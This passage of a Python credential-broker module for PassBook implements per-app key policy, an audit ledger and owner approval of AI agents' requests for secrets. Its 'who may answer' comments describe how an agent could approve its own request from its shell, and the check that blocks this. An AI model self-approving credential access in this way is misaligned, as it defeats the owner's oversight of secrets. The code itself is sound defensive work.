# SPDX-License-Identifier: Apache-2.0
# Copyright 2026 Rizzma, Inc.
"""PassBook broker — one door for credential reads, and a complete record of them.

Optional companion to `passbook.py`. Everything works without it; this closes
the holes in the audit trail and adds per-app least privilege.

## Read this before you trust it

**This does not stop malware.** A process running as you can connect to the
socket and claim to be any app it likes. There is nothing in the request that
proves otherwise, and any secret an app could use to prove itself would sit on
the same disk the attacker can already read. Verifying a caller's identity needs
the operating system to vouch for it — a code-signed binary and a keychain ACL
on macOS, something different again on Linux and Windows — and that is a
signing-and-distribution project, not this file.

So do not read "denied" in the ledger as "an attacker was stopped".

## What it actually buys you

**The audit stops being voluntary.** Without a broker, each app has to opt into
stamping its own reads. This one does; a vendored `passbook.py` in someone
else's project does not. The ledger therefore has holes shaped exactly like the
apps least likely to be careful. The broker stamps every request it serves,
whether or not the client ever heard of stamping.

**Least privilege for honest code.** The far more common accident is not malware
but a tool that reads the whole environment because that was the easy call —
and then logs it, or ships it in a crash report. An app granted three keys gets
three, and the other 270 never enter its process.

**A policy you can derive rather than guess.** `audit` mode grants everything
and records it; `passbook broker policy --learn` turns what it saw into a
starting policy; `deny` mode then holds apps to it. Writing a policy first, from
imagination, is how these things end up permanently in audit mode.

## Shape

A newline-delimited JSON request on a `0600` Unix socket. The socket's mode is
the only access control there is: your user account, and nothing else on the
machine. Values are read from the store per request rather than held in memory,
so a key added a moment ago is visible and a long-lived process is not sitting
on a copy of everything.
"""

from __future__ import annotations

import base64
import contextlib
import hashlib
import json
import os
import re
import secrets
import select
import socket
import sqlite3
import subprocess
import sys
import threading
import time
import urllib.parse
from pathlib import Path
from typing import Any, Callable, Iterable, Mapping, Sequence

# One service, one copy of its state. Run as `python -m passbook_broker` this module is `__main__`, and every
# `import passbook_broker` elsewhere in the service loaded a second copy with its own `_VAULT_STATE`, in which no
# vault had ever been opened. A paired agent's request read that copy and was told PassBook was locked while the
# vault stood open (2026-12-14). Registered before anything below can import it by name.
if __name__ == "__main__":
    sys.modules.setdefault("passbook_broker", sys.modules[__name__])

import passbook
import passbook_access as access

__all__ = [
    "POLICY_FILENAME",
    "signin",
    "signout",
    "vault_status",
    "SOCKET_FILENAME",
    "clear_strays",
    "learn_policy",
    "pending",
    "resolve",
    "read_policy",
    "request_through_broker",
    "running",
    "serve",
    "start",
    "status",
    "stop",
    "strays",
    "write_policy",
]

SOCKET_FILENAME = "broker.sock"
PID_FILENAME = "broker.pid"
POLICY_FILENAME = access.POLICY_FILENAME
SPEC_VERSION = 1

# How a running broker names itself in `ps`, which is the only thing left to ask
# once its store — and with it its socket, its pid file and every other trace —
# has been deleted out from under it.
SERVE_FLAG = "--serve"
ROOT_FLAG = "--root"

# How often the serve loop checks that the socket it bound is still the socket
# at its path. Two seconds is nothing — two `stat` calls — and it bounds how
# long a broker whose store has been deleted can go on holding a data key.
STORE_CHECK_SECONDS = 2.0

CONNECT_TIMEOUT = 2.0
# A request in `ask` mode is waiting on a person, so the client has to outlast
# the broker's own patience or it would hang up on an approval that was coming.
REQUEST_TIMEOUT = 120.0
MAX_REQUEST_BYTES = 64 * 1024


# Which door this platform can offer. Everything below the transport — the
# protocol, the policy, the ledger, the sessions — is the same either way; only
# the thing that carries the bytes differs.
_WINDOWS = os.name == "nt"
if _WINDOWS:  # pragma: no cover - selected by platform
    import passbook_pipe
else:
    passbook_pipe = None

# From Windows' CreateProcess flags. Spelled out rather than imported, because
# `subprocess.DETACHED_PROCESS` does not exist on the platforms that never need
# it, and this module has to import everywhere.
_DETACHED_PROCESS = 0x00000008
_CREATE_NEW_PROCESS_GROUP = 0x00000200

# What OpenProcess answers for a pid that is not running, which is how Windows
# says what POSIX says with ProcessLookupError.
_ERROR_INVALID_PARAMETER = 87

_BIND_LOCK = threading.Lock()

# AF_UNIX paths are capped by the kernel — 104 bytes on macOS, 108 on Linux —
# and it is the *path*, not the directory, that has to fit. A deep HIVE_HOME
# (a test tree, a container mount, anything under a long home) therefore fails
# at bind with "path too long" and no hint that the socket is the problem.
_SOCKET_PATH_LIMIT = 96


@contextlib.contextmanager
def _bindable(path: Path):
    """Yield a name short enough to bind or connect, from the socket's directory.

    Binding a bare filename from inside the directory keeps the path under the
    limit however deep the directory is. `chdir` is process-wide, so it is held
    for the syscall only and behind a lock.
    """
    if len(str(path).encode("utf-8")) < _SOCKET_PATH_LIMIT:
        yield str(path)
        return
    with _BIND_LOCK:
        previous = os.getcwd()
        os.chdir(str(path.parent))
        try:
            yield path.name
        finally:
            os.chdir(previous)


def socket_path(root: Path | None = None) -> Path:
    return (Path(root) if root is not None else passbook.root()) / SOCKET_FILENAME


def pid_path(root: Path | None = None) -> Path:
    return (Path(root) if root is not None else passbook.root()) / PID_FILENAME


def store_root(root: Path | None = None) -> Path:
    return Path(root) if root is not None else passbook.root()


def endpoint(root: Path | None = None) -> str:
    """Where the broker listens, in the form this platform names it.

    A path to a socket file on macOS and Linux; a pipe name on Windows, where
    the namespace is machine-wide rather than a directory. Anything that only
    wants to *show* the address asks this, so nothing has to know which.
    """
    if _WINDOWS:
        return passbook_pipe.pipe_name(store_root(root))
    return str(socket_path(root))


class _UnixListener:
    """The AF_UNIX server, behind the same few calls the pipe server offers."""

    def __init__(self, server: socket.socket, path: Path) -> None:
        self._server = server
        self._path = path

    def accept(self):
        connection, _ = self._server.accept()
        return connection

    def settimeout(self, seconds: float | None) -> None:
        self._server.settimeout(seconds)

    def identity(self):
        """Device and inode of the socket, or None if it is not there.

        Not the path: a broker restarted under us finds a socket at its own
        name that belongs to its replacement, and treating that as "still fine"
        is how two brokers end up fighting over one name.
        """
        try:
            got = self._path.stat()
        except OSError:
            return None
        return (got.st_dev, got.st_ino)

    def close(self, *, unlink: bool = True) -> None:
        self._server.close()
        if unlink:
            self._path.unlink(missing_ok=True)


def _listen(root: Path | None):
    """Open the door, as narrowly as this platform allows."""
    if _WINDOWS:
        # The pipe carries its own DACL; there is no file to chmod.
        return passbook_pipe.PipeServer(endpoint(root))

    path = socket_path(root)
    if path.exists():
        path.unlink()  # a stale socket from a process that did not clean up
    server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    # Create it unreachable, then narrow — never briefly world-connectable.
    previous_umask = os.umask(0o177)
    try:
        with _bindable(path) as name:
            server.bind(name)
    finally:
        os.umask(previous_umask)
    os.chmod(path, 0o600)
    server.listen(16)
    return _UnixListener(server, path)


# ── policy, delegated ──────────────────────────────────────────────────────
#
# The decision itself lives in `passbook_access.py`, which needs no daemon and
# can be reasoned about on its own. What is left here is the part that genuinely
# needs a live process: holding a request open while a person answers it.

read_policy = access.read_policy
write_policy = access.write_policy
policy_path = access.policy_path


def learn_policy(*, root: Path | None = None, mode: str = "always") -> dict[str, Any]:
    """Build a policy from what the ledger shows apps have actually asked for.

    Deriving it beats writing one: a policy invented up front is wrong in ways
    that only show up as a broken app later, which is how a machine ends up
    parked in permissive mode forever.
    """
    try:
        import passbook_stamp
    except ImportError:
        return {"version": access.POLICY_VERSION, "default": {"mode": "never"}, "apps": {}}
    seen: dict[str, set[str]] = {}
    for row in passbook_stamp.read_stamps(limit=100000, root=root):
        if row.get("op") not in {"read", "denied"}:
            continue
        app = str(row.get("app") or "").strip()
        if not app:
            continue
        seen.setdefault(app, set()).update(str(key) for key in row.get("keys") or [])
    return {
        "version": access.POLICY_VERSION,
        # Everything an app was seen to need becomes explicit; anything else
        # falls to the machine default, which the caller chooses.
        "default": {"mode": "never"},
        "apps": {
            app: {"default": {"mode": "never"},
                  "keys": {key: {"mode": mode} for key in sorted(keys)}}
            for app, keys in sorted(seen.items())
        },
    }


# ── approvals ──────────────────────────────────────────────────────────────
#
# `ask` only works if someone can answer, so the broker keeps a queue a person
# (or a UI, or a passkey ceremony) can see and act on. Requests wait here rather
# than failing immediately, because a credential read that fails the instant you
# step away from the keyboard is a policy nobody keeps switched on.

# Just under what passbook_agents waits for the owner (OWNER_WAIT), so "nobody answered" is said by the card.
PAIRED_APPROVAL_SECONDS = 525.0
_ASKING = threading.local()  # what the request being asked about on this thread is


def _approval_timeout() -> float:
    """How long a request waits for a person before it gives up.

    Read per call rather than frozen at import so a test — or a machine where a
    minute is the wrong answer — can set it without restarting anything.

    A minute and a half is for somebody at the machine. A phone has to be noticed, picked up and
    unlocked first, so a machine with a phone linked waits three minutes unless it was told a number.
    The caller's socket timeout is this same function plus a margin, so the two stay in step.

    It was a minute until 1.10.50. Liam, 2026-12-01: "the timeout is set very, very low ... by the
    time I get to it, the request is already bad". Not much longer than this: Claude Code stops a
    command after two minutes unless told otherwise, and the command still has to run once allowed.
    What makes a slow answer count is LATE_SECONDS below, not a longer wait here.

    A paired agent's request waits PAIRED_APPROVAL_SECONDS: no command is held open for it, the agent reads
    the answer when it comes.
    """
    explicit = os.environ.get("PASSBOOK_APPROVAL_TIMEOUT", "").strip()
    if explicit:
        try:
            return max(1.0, float(explicit))
        except ValueError:
            return APPROVAL_SECONDS
    if getattr(_ASKING, "paired", False):
        return PAIRED_APPROVAL_SECONDS
    return PHONE_APPROVAL_SECONDS if _phone_linked() else APPROVAL_SECONDS


APPROVAL_SECONDS = 90.0


PHONE_APPROVAL_SECONDS = 180.0
# The app name `passbook phone ping` reads the bot token under. A request from it is never itself
# sent to a phone, or a token kept behind "ask" would have every request announce another.
PHONE_APP = "passbook-phone"


def _phone_linked(root: Path | None = None) -> bool:
    try:
        import passbook_phone
        return passbook_phone.any_linked(store_root(root))
    except Exception:  # noqa: BLE001 - a phone is optional; anything wrong with it means "no phone"
        return False


def _ask_phones(request_id: str) -> None:
    """Carry a held request to its owner's phone, if one is linked (passbook_phone.py).

    Never raises and never waits: the request is already waiting at the machine, and a phone is one
    more place it can be answered from, not a thing it depends on. Only a request to USE a key goes
    to a phone; adding, changing or deleting one is answered in front of the store.
    """
    try:
        import passbook_phone
        with _PENDING_LOCK:
            item = dict(_PENDING.get(request_id) or {})
        if not item or item.get("kind") not in passbook_phone.ASKABLE_KINDS or item.get("app") == PHONE_APP:
            return
        root = Path(item["_root"])
        if not passbook_phone.any_linked(root):
            return
        threading.Thread(target=_phone_round, args=(request_id, item, root), daemon=True,
                         name="passbook-phone").start()
    except Exception:  # noqa: BLE001
        return


def _phone_round(request_id: str, item: Mapping[str, Any], root: Path) -> None:
    """Send one request to the linked phones and act on the first answer a phone really signed."""
    try:
        import passbook_phone
        seconds = float(item.get("wait") or _approval_timeout())  # as long as its card is up
        name = item["app"]
        sent = passbook_phone.ask(rid=request_id, app=name, keys=list(item["keys"]), reason=item["reason"],
                                  kind=item["kind"], workspace=item["workspace"], seconds=seconds, root=root)
        if not sent:
            return
        _ping_phone(root)
        event: threading.Event = item["event"]
        deadline = time.monotonic() + seconds
        verdict = None
        while time.monotonic() < deadline and not event.wait(2.0):
            verdict = passbook_phone.poll(sent, root=root)
            if verdict is not None:
                break
        if verdict is not None and not event.is_set():
            who = f"phone: {verdict['label'] or 'a phone'}"
            # Written before the answer takes effect, and under its own name: an answer that came
            # from a phone has to be findable as one, whatever happens to the request after it.
            _record("approve" if verdict["approve"] else "denied", item["keys"], app=item["app"],
                    granted=bool(verdict["approve"]), reason=f"answered from {who}", workspace=item["workspace"], root=root)
            resolve(request_id, approve=bool(verdict["approve"]),
                    remember="1h" if verdict["approve"] and verdict["remember"] else "", approved_by=who)
        passbook_phone.withdraw(sent, root=root)
    except Exception:  # noqa: BLE001
        return


def _ping_phone(root: Path) -> None:
    """Tell the owner's Telegram bot a request is waiting, if balance alerts already use one.

    Done by a separate `passbook phone ping`, not here: the bot's token is a credential like any
    other, and it is read the way every credential is read, through the broker's own front door
    with its own row in the record, rather than lifted out of the broker's memory by the broker.
    """
    if os.environ.get("PASSBOOK_NO_NOTIFY"):
        return
    try:
        _start_own(["phone", "ping"], root if os.environ.get("HIVE_HOME") else None)
    except (OSError, subprocess.SubprocessError):
        pass

_PENDING: dict[str, dict[str, Any]] = {}
_PENDING_LOCK = threading.Lock()
TRANSACT = "transact"  # a request to sign one transaction (passbook_tx, `ask_transaction`)
_SENDING: dict[str, dict[str, Any]] = {}  # allowed ones, by their card's id, until a little after they end (`_sending`)
SENDING_SHOWN_SECONDS = 120

# ── an answer that comes after its agent stopped waiting ──────────────────
#
# Liam, 2026-12-01: "by the time I get to it, the request is already bad and the agent already said it
# timed out." A request to use keys waited a minute and was thrown away, so an Allow given a little late
# did nothing; the agent tried again and a new request took the old one's place. One task asked thirteen
# times that morning, and in two days 1,634 of 1,688 requests that reached the window ran out of time.
#
# Now a request to use keys stays in PassBook for LATE_SECONDS after its agent stops waiting, marked as
# stopped. Allowed then, it leaves a pass: the same agent's next try with those keys (same app, workspace
# and project) goes through without asking, once, within LATE_SECONDS of the answer. A longer span picked
# then is a standing grant as usual. And a try that arrives while one is open, waiting or stopped, joins
# it instead of asking again. A request to add, change or remove a key is not kept: it is answered while
# its command waits, or not at all.
LATE_SECONDS = 30 * 60
_LATE_PASSES: list[dict[str, Any]] = []


def _sweep_late(now: float) -> None:
    """Forget stopped requests and passes older than LATE_SECONDS. Called with _PENDING_LOCK held."""
    for request_id in [request_id for request_id, item in _PENDING.items()
                       if item.get("_stopped_at") and not item.get("_waiters")
                       and now - float(item["_stopped_at"]) > LATE_SECONDS]:
        _PENDING.pop(request_id, None)
    _LATE_PASSES[:] = [held for held in _LATE_PASSES if held["expires"] > now]


def _open_request(app: str, agent: str, keys: list[str], workspace: str, project: str,
                  kind: str = "read", host: str = "", command: str = "", detail: str = "") -> dict[str, Any] | None:
    """A request to use exactly these keys (or, for `send`, to send them to this host; for `run`, to put them
    into this command), from the same asker, not yet answered. Called with the lock held.

    `detail` is the endpoint when the answer depends on it (a risky request, or a key its owner allows one
    endpoint at a time; `_endpoint_detail`): such a request joins only a card for the same endpoint, so a yes
    is never given to a request its card did not show."""
    wanted = sorted(keys)
    for item in _PENDING.values():
        if (item["kind"] == kind and not item["decision"] and item["app"] == app
                and (item.get("agent") or "") == (agent or "") and item["workspace"] == workspace
                and (item.get("project") or "") == (project or "") and item["keys"] == wanted
                and (item.get("host") or "") == (host or "")
                and (item.get("command") or "") == (command or "")
                and (item.get("_detail") or "") == (detail or "")):
            return item
    return None


def _late_words(by: str) -> str:
    return ("allowed once, by the message you shared" if by == SHARED else
            f"allowed in PassBook after it had stopped waiting: this try, once (answered by {by})")


def _spend_late_pass(app: str, agent: str, keys: Iterable[str], workspace: str, project: str,
                     command: str = "") -> str:
    """Spend a pass left by a late Allow that covers these keys. Returns who allowed it, or "".

    A pass from a guarded key's command question (`command`) is spent only on that command's guard check."""
    wanted = set(keys)
    now = time.time()
    with _PENDING_LOCK:
        _sweep_late(now)
        for held in _LATE_PASSES:
            if (held["app"] == app and held["agent"] == (agent or "") and held["workspace"] == workspace
                    and held["project"] == (project or "") and wanted <= set(held["keys"])
                    and (held.get("command") or "") == (command or "")):
                _LATE_PASSES.remove(held)
                return held["approved_by"] or "owner"
    return ""


# ── a standing answer settles the requests it covers ──────────────────────
#
# Liam, 2026-12-01: "if I've given an agent the permission to use a key or a set of keys for 1 month, and
# there are previous requests for that same key or same set of keys, then those should clear from the
# request screen. And if it's the same agent, then they should be granted."
#
# One agent leaves several requests for one key: two projects, or its shell and its MCP server, each make
# a card of their own. A span covers the agent whatever it calls itself, so the first answer already
# decided the rest, and nothing looked back at them. Now every standing answer does:
#
#   * what it covers is granted. The test is the decision the next try would get (access.decide_key), not
#     the names on the card, so a rule, a project or an audience that would refuse it still does;
#   * what it covers in part asks only for the rest;
#   * another agent's request for the same keys is cleared if nothing is waiting on it any more. It is
#     given nothing, and its next try asks. One that a command is waiting on now stays: taking it off the
#     screen would be answering no for the owner.


def _settle_covered(grant: Mapping[str, Any] | None, *, root: Path | None, only: str = "") -> dict[str, int]:
    """Settle the open requests a standing grant has just decided. Says how many, and never raises.

    `only` looks at one request, for one that was queued while the grant was being written.
    """
    settled = {"granted": 0, "narrowed": 0, "cleared": 0}
    home = str(store_root(root))
    with _PENDING_LOCK:
        # A guarded key's command question: an agent's span answers it in any command (`_guard_commands`), and
        # `decide_key` below checks the span is that agent's. A program that only names itself is answered by
        # a grant that names the command.
        open_now = [dict(item) for item in _PENDING.values()
                    if item.get("kind") == "read" and not item.get("decision") and item.get("_root") == home
                    and (not only or item["id"] == only)
                    and (not item.get("command")
                         or (grant and (item["command"] in (grant.get("commands") or [])
                                        or (grant.get("agent") and item.get("agent")))))]
    if not open_now:
        return settled
    grant = grant or {}
    granted_keys = set(grant.get("keys") or [])
    span = (access.describe_grant(int(grant.get("duration_seconds") or 0)) if grant else "").strip()
    rows: list[tuple[str, list[str], str, bool, str, str]] = []
    try:
        policy = read_policy(root)
        for seen in open_now:
            who = seen.get("asker") or seen["app"]
            verdicts = {key: access.decide_key(seen["app"], key, policy, root=root, workspace=seen["workspace"],
                                               project=seen.get("project") or "", agent=seen.get("agent") or "")
                        for key in seen["keys"]}
            # Covered by a grant the owner gave (`session`), not by a rule: a rule is not an answer to this.
            needs = [key for key, verdict in verdicts.items()
                     if verdict["outcome"] != "grant" or not verdict.get("session")]
            if seen.get("command"):
                # A guarded key's command question, answered as `_guard_commands` answers it.
                needs = [key for key in seen["keys"]
                         if not access.command_session_covers(seen["app"], key, seen["command"], root=root,
                                                              workspace=seen["workspace"], agent=seen.get("agent") or "")
                         and not (seen.get("agent") and access.session_covers(
                             seen["app"], key, root=root, workspace=seen["workspace"], agent=seen["agent"]))]
            with _PENDING_LOCK:
                item = _PENDING.get(seen["id"])
                if item is None or item["decision"] or item["keys"] != seen["keys"]:
                    continue  # answered, or changed, while it was being looked at
                idle = bool(item.get("_stopped_at")) and not item.get("_waiters")
                if not needs:
                    item["decision"] = "approve"
                    item["approved_by"] = grant.get("approved_by") or "owner"
                    if idle:
                        _PENDING.pop(item["id"], None)
                    item["event"].set()
                    settled["granted"] += 1
                    rows.append(("approve", item["keys"], item["app"], True, item["workspace"],
                                 f"{who} is covered by the permission already given{f' ({span})' if span else ''}: "
                                 "its open request was granted"))
                elif len(needs) < len(item["keys"]):
                    dropped = [key for key in item["keys"] if key not in needs]
                    item["keys"] = sorted(needs)
                    settled["narrowed"] += 1
                    rows.append(("approve", dropped, item["app"], True, item["workspace"],
                                 f"{who} is covered by the permission already given{f' ({span})' if span else ''}: "
                                 "its open request now asks only for the rest"))
                elif (idle and granted_keys and set(item["keys"]) <= granted_keys
                      and item["workspace"] == grant.get("workspace")):
                    _PENDING.pop(item["id"], None)
                    settled["cleared"] += 1
                    rows.append(("denied", item["keys"], item["app"], False, item["workspace"],
                                 f"{who}'s stopped request was cleared, not granted, when another agent was "
                                 "allowed these keys: its next try asks again"))
    except Exception:  # noqa: BLE001 - the grant itself stands; tidying the list must not undo the answer
        pass
    for op, keys, app, granted, workspace, reason in rows:
        _record(op, keys, app=app, granted=granted, reason=reason[:200], workspace=workspace, root=root)
    return settled


# ── a week picked in the agent's chat: Touch ID at once ───────────────────
#
# Liam, 2026-12-02: "When I press 1 week in the Scout notch for the approval, it does nothing at all. It's supposed
# to bring up the Touch ID prompt". The notch showed Claude Code's PassBook question card, and a week is not granted
# from a chat: the run that followed queued an ordinary request in the window, which waited for another press there
# and then for Touch ID. Nothing came up where he was looking. He pressed "1 week" four times in eleven minutes
# (10:42 to 10:53 UTC), and each request ran out.
#
# Now the span picked in the chat is remembered for a few minutes, and when that agent's run queues the request,
# PassBook's app is handed `passbook://answer?id=…&for=…` (app/src-tauri/src/answer.rs): Touch ID comes up at once,
# naming the agent, the keys and the span, and the app answers. Nothing is granted here: the app asks, and the
# person's finger decides. A span the request does not offer as a choice ("2 weeks", typed under Other) is left to
# the window as before.

TOUCH_ID_WISH_SECONDS = 180.0
_TOUCH_ID_WISHES: list[dict[str, Any]] = []
_LINK_SPANS = {7 * 86400: "7d", 30 * 86400: "30d"}


def _link_span(seconds: int) -> str:
    """The span word for a link, from what `question_said` read: 0 means until ended."""
    return "forever" if not seconds else _LINK_SPANS.get(int(seconds), "")


def _wish_touch_id(*, app: str, agent: str, workspace: str, project: str, keys: Iterable[str],
                   span: str, said: str, where: str = "Claude Code's question card") -> None:
    if not span:
        return
    now = time.time()
    with _PENDING_LOCK:
        _TOUCH_ID_WISHES[:] = [wish for wish in _TOUCH_ID_WISHES if wish["expires"] > now]
        _TOUCH_ID_WISHES.append({"app": app, "agent": agent or "", "workspace": workspace, "project": project or "",
                                 "keys": sorted(set(keys)), "span": span, "said": said, "where": where,
                                 "expires": now + TOUCH_ID_WISH_SECONDS})


def _take_touch_id_wish(app: str, agent: str, workspace: str, project: str, keys: Iterable[str]) -> dict[str, Any]:
    """The span the owner picked in the chat for exactly this request, once. Called with _PENDING_LOCK held."""
    now = time.time()
    wanted = sorted(set(keys))
    for wish in list(_TOUCH_ID_WISHES):
        if wish["expires"] <= now:
            _TOUCH_ID_WISHES.remove(wish)
        elif (wish["app"] == app and wish["agent"] == (agent or "") and wish["workspace"] == workspace
              and wish["project"] == (project or "") and wish["keys"] == wanted):
            _TOUCH_ID_WISHES.remove(wish)
            return wish
    return {}


def _touch_id_wished(app: str, agent: str, workspace: str, project: str, keys: Iterable[str]) -> bool:
    now = time.time()
    wanted = sorted(set(keys))
    with _PENDING_LOCK:
        return any(wish["expires"] > now and wish["app"] == app and wish["agent"] == (agent or "")
                   and wish["workspace"] == workspace and wish["project"] == (project or "") and wish["keys"] == wanted
                   for wish in _TOUCH_ID_WISHES)


def _ask_touch_id(request_id: str, span: str) -> None:
    """Hand PassBook's app the request to confirm with Touch ID now. Never raises and never waits."""
    if sys.platform != "darwin" or os.environ.get("PASSBOOK_NO_LAUNCH") or os.environ.get("PASSBOOK_NO_NOTIFY"):
        return
    url = f"passbook://answer?id={request_id}&for={span}"

    def go() -> None:
        try:
            # In the background: the prompt is what comes up, not the window. Without an agent's markers, like
            # every other start of the app from here.
            subprocess.run(["open", "-g", url], capture_output=True, timeout=10, env=access.without_agent_markers())
        except (OSError, subprocess.SubprocessError):
            pass

    threading.Thread(target=go, daemon=True, name="passbook-touch-id").start()


def pending(kept: bool = False) -> list[dict[str, Any]]:
    """Requests a program is waiting on a person for. Key names, never values.

    A request whose agent stopped waiting has expired and is not shown. Liam, 2026-12-18: "if I get a lot of requests
    while I'm asleep or I'm away from the computer, they stack up like crazy ... like 100 clicks in PassBook ... If
    requests expire, they should just be removed from the screen." It is still kept for LATE_SECONDS, unseen, so the
    same agent's next try joins it (`_open_request`) and brings back one card rather than adding another. One its
    owner is answering already stays: Touch ID was raised for it (`touch_id`, picked in the agent's chat), or it was
    opened ahead of its re-run by such an answer (`_ahead`). `kept` lists the expired ones as well, for a check."""
    with _PENDING_LOCK:
        _sweep_late(time.time())
        # An answered one stays here for the instant its waiting command takes to collect the answer.
        return [{key: value for key, value in item.items() if key != "event" and not key.startswith("_")}
                for item in _PENDING.values()
                if not item.get("decision")
                and (kept or not item.get("_stopped_at") or item.get("_ahead") or item.get("touch_id"))]


def _queue(app: str, keys: list[str], reason: str,
           kind: str = "read", *, workspace: str = "", project: str = "",
           root: Path | None = None,
           caller: Mapping[str, Any] | None = None, agent: str = "",
           account: str = "", face: Mapping[str, str] | None = None,
           host: str = "", matches: Mapping[str, str] | None = None,
           once_only: bool = False, command: str = "", operation: bool = False,
           send: Mapping[str, str] | None = None,
           also_send: dict[str, Any] | None = None,
           transaction: Mapping[str, Any] | None = None) -> tuple[str, threading.Event]:
    party = _party_of(caller)
    where = _where_of(caller)
    workspace = workspace or _here(root)
    with _PENDING_LOCK:
        _sweep_late(time.time())
        # A `passbook use` card asks about the endpoint too, so what its yes covers is held to that as well.
        detail = str((send or also_send or {}).get("detail") or "")
        same = (_open_request(app, agent, keys, workspace, project, kind, host, command, detail)
                if kind in ("read", "send") else None)
        if same is not None:
            # The same agent asking again for the same keys: one request, not a second card.
            revived = bool(same.pop("_stopped_at", None))
            # Opened the moment the owner answered in the chat (_chat_answered): its Touch ID is already up.
            ahead = bool(same.pop("_ahead", False))
            revived = revived and not ahead
            same.pop("stopped", None)
            same["_waiters"] = int(same.get("_waiters") or 0) + 1
            if revived:
                same["asked"] = access._stamp(access._now())
                same["wait"] = int(_approval_timeout())
            if party:
                same["_party"] = party
                _ASKERS[party] = time.time()
            if operation:
                same["operation"] = True
            if also_send is not None:
                same["_also_send"], same["sends"] = also_send, _sends_shown(also_send)
            joined = (same["id"], same["event"])
        else:
            joined = None
        wish = _take_touch_id_wish(app, agent, workspace, project, keys) if kind == "read" else {}
        if joined is not None and wish:
            same["touch_id"] = wish["span"]
    if joined is not None:
        if wish:
            _record("ask", keys, app=app, granted=False,
                    reason=f"{wish['said']} picked in {wish['where']}: PassBook asked for Touch ID at once",
                    workspace=workspace, root=root)
            _ask_touch_id(joined[0], wish["span"])
        if revived:
            notify(kind, access.agent_label(agent) if agent else app, sorted(keys), host=host)
            _ask_phones(joined[0])
        return joined
    request_id = secrets.token_hex(4)
    event = threading.Event()
    with _PENDING_LOCK:
        _PENDING[request_id] = {
            "id": request_id, "app": app, "keys": sorted(keys), "reason": reason,
            "kind": kind,
            # The identity the service established for the request and its display name.
            "agent": agent, "asker": _asker(app, agent),
            # Who signed the agent that asked, when its signature was checked: the card says so, so a borrowed
            # name ("Claude Code (not verified)") is the exception that stands out. Liam, 2026-12-18: "We need
            # to try to find a way to verify apps properly so that we have a much better sense of like what we
            # should allow or what we should not allow."
            "signed_by": (signed_by := _signer_of(agent, caller)),
            "signed_logo": _publisher_logo(signed_by, root),
            # The account the agent says it is signed in to (its word), and what the
            # system reports about the asking process: its folder, the app it runs
            # under, whether it came in over SSH (passbook_lineage.where_from).
            "account": account if agent else "", "where": where,
            # The agent's own picture and what sort of agent it is, for its card's face.
            "picture": (face or {}).get("picture", ""), "agent_kind": (face or {}).get("kind", ""),
            "workspace": workspace, "project": project,
            "_root": str(store_root(root)), "_waiters": 1,
            "asked": access._stamp(access._now()), "decision": "", "event": event,
            # How long it will wait, and what its owner may answer. A surface that
            # draws this request (the window, a host app) offers these and no others.
            "wait": int(_approval_timeout()),
            "choices": ([dict(choice) for choice in access.GRANT_CHOICES if not once_only or not choice["for"]]
                        if kind == "read" else list((transaction or {}).get("choices") or [])),
            # A transaction to sign (`ask_transaction`): what the network says it does, in the words every surface
            # shows, and where the allowance its owner picked is written.
            **({"tx": dict(transaction["shown"]), "_picked": transaction["picked"]} if transaction else {}),
            # Asked by a program PassBook cannot name: a yes is for this use, and no span is offered or taken.
            "_once": bool(once_only),
            **({"operation": True} if operation else {}),
            # A `passbook use` card whose keys would go to a host they have not been allowed yet: its yes answers
            # that too (`_review_operation`), so the owner is asked once, not twice in a row.
            **({"_also_send": also_send, "sends": _sends_shown(also_send)} if also_send is not None else {}),
            "_party": party,
            # The span the owner picked in the agent's chat, for which Touch ID was asked at once; "" when none.
            "touch_id": wish.get("span", ""),
            # A `send`: the host these keys would go to, and for each key the word in its name that the
            # host's name carries too ("" where none does, which the card shows as a warning).
            **({"host": host, "matches": {key: str((matches or {}).get(key) or "") for key in sorted(keys)}}
               if kind == "send" else {}),
            # A `send`'s method and path; `risky`, the plain reason it is asked every time ("" when it is not),
            # in which case a yes lets this one request through and keeps nothing; and `keeps`, what a yes adds
            # to the keys' guards (the host, or `METHOD host/path` for a key allowed one endpoint at a time).
            **({"method": str((send or {}).get("method") or ""), "path": str((send or {}).get("path") or ""),
                "risky": str((send or {}).get("risky") or ""), "keeps": str((send or {}).get("keeps") or "")}
               if kind == "send" else {}),
            "_detail": detail,
            # A guarded key's question: the command it would go into, which its guard does not name.
            **({"command": command} if command else {}),
        }
        if party:
            _ASKERS[party] = time.time()
    # A grant written between the decision to ask and now has already answered this.
    if kind == "read" and _settle_covered(None, root=root, only=request_id)["granted"]:
        return request_id, event
    if wish:
        _record("ask", keys, app=app, granted=False,
                reason=f"{wish['said']} picked in {wish['where']}: PassBook asked for Touch ID at once",
                workspace=workspace, root=root)
        _ask_touch_id(request_id, wish["span"])
    notify(kind, access.agent_label(agent) if agent else app, sorted(keys), host=host)
    _ask_phones(request_id)
    return request_id, event


# ── who may answer ─────────────────────────────────────────────────────────
#
# A request used to be answered by anything that could reach this socket, and the
# program best placed to do that is the one that asked: `passbook approve <id>`
# from the agent's own shell. passbook_lineage.py explains what can be told
# apart and what cannot. The rule it gives this file:
#
#   an approval from inside the session that asked is refused,
#   unless it comes with the vault's password
#
# Declining is always accepted: a program may always take less. A phone's answer
# never comes through the socket (it is verified by its signature and applied in
# this process), so it is not subject to this at all.
#
# `PASSBOOK_OWNER_CHECK=off` in the BROKER's environment turns it off. It is read
# from this process, not from the caller, so a caller cannot set it for itself:
# changing it means restarting the broker, which locks the vault.

OWNER_CHECK_ENV = "PASSBOOK_OWNER_CHECK"
OWNER_REQUIRED = "owner-required"
# Sessions that have been made to ask, by the top of each. One that had to ask
# may not then unlock everything for itself instead.
_ASKERS: dict[int, float] = {}
_ASKER_SECONDS = 24 * 3600.0
_PASSWORD_FAILS: list[float] = []
_PASSWORD_TRIES, _PASSWORD_WINDOW = 5, 600.0


def _owner_check_on() -> bool:
    return os.environ.get(OWNER_CHECK_ENV, "").strip().lower() not in {"off", "0", "no", "false"}


def _where_of(caller: Mapping[str, Any] | None) -> dict[str, Any]:
    """Where the asking process runs, as the system reports it. Empty when it cannot be told."""
    pid = int((caller or {}).get("pid") or 0)
    if not pid:
        return {}
    try:
        import passbook_lineage
        return passbook_lineage.where_from(pid)
    except Exception:  # noqa: BLE001 - describing the asker must never fail the asking
        return {}


def _party_of(caller: Mapping[str, Any] | None) -> int:
    """The top of the session a caller runs in, or 0 when that cannot be told."""
    pid = int((caller or {}).get("pid") or 0)
    if not pid or not _owner_check_on():
        return 0
    try:
        import passbook_lineage
        return passbook_lineage.party(pid, passbook_lineage.table())
